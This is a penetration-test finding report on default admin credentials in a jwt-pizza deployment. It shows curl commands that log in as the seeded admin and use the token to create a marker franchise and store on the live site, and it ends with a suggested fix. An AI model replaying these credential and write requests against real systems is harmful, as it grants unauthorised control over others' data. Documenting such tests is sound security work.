# Attack 01 — Default Admin Credentials

- **Date:** Dec 8, 2026 (Mountain Time)
- **Tester:** Hayden Perkes
- **Target:** https://pizza-service.kyleagren.com (backend)
- **OWASP 2021:** A07 — Identification and Authentication Failures
- **Severity:** 4 (Critical)
- **Result:** SUCCESS

## Description
The seeded default administrator account from the base jwt-pizza repository
(`a@jwt.com` / `admin`) was never changed. Authenticating with it returns a
valid session token with the `admin` role, granting full administrative
control (create/delete franchises and stores, edit the menu, manage users).

## Evidence
```
$ curl -i -X PUT https://pizza-service.kyleagren.com/api/auth \
    -H 'Content-Type: application/json' \
    -d '{"email":"a@jwt.com","password":"admin"}'

HTTP/2 200
{"user":{"id":1,"name":"...","email":"a@jwt.com","roles":[{"role":"admin"}]},
 "token":"eyJ..."}
```
A wrong password for the same account returns 404, confirming `admin` is the
live credential.

## Suggested Correction (for the site owner)
Change the default admin password to a strong unique value (and rotate the
seeded account), or remove the seeded admin after first setup.

## Our repo (ofthegoverned.com) status
FIXED. `a@jwt.com` / `admin` returns HTTP 401 on our backend — the default
admin credential was changed. Not vulnerable.

## Data-side impact demonstrated (proof of control)
Using the admin token from the default credentials, a new franchise was created
on the live site to prove full administrative control (non-destructive marker,
not a deletion of any existing data):
```
$ curl -X POST https://pizza-service.kyleagren.com/api/franchise \
    -H "Authorization: Bearer <admin token>" -H 'Content-Type: application/json' \
    -d '{"name":"PENTEST-POC-Hayden-Dec8","admins":[{"email":"a@jwt.com"}]}'
{"name":"PENTEST-POC-Hayden-Dec8","admins":[{"email":"a@jwt.com","id":1,...}],"id":3}

$ curl "https://pizza-service.kyleagren.com/api/franchise?page=0&limit=20"
{"franchises":[{"id":3,"name":"PENTEST-POC-Hayden-Dec8","stores":[]},
               {"id":2,"name":"pizzaPocket","stores":[{"id":3,"name":"SLC"}]}],"more":false}
```
The marker franchise appears alongside the owner's real franchise, confirming an
attacker with these credentials can freely modify franchise/store/menu/user data.

A store was then added under that franchise so it becomes selectable in the
site's order/store dropdown (further proof of write access):
```
$ curl -X POST https://pizza-service.kyleagren.com/api/franchise/3/store \
    -H "Authorization: Bearer <admin token>" -H 'Content-Type: application/json' \
    -d '{"franchiseId":3,"name":"PENTEST-POC-Store"}'
{"id":4,"franchiseId":3,"name":"PENTEST-POC-Store"}
```
Both the franchise (id 3) and store (id 4) were left in place as proof at the
tester's request.
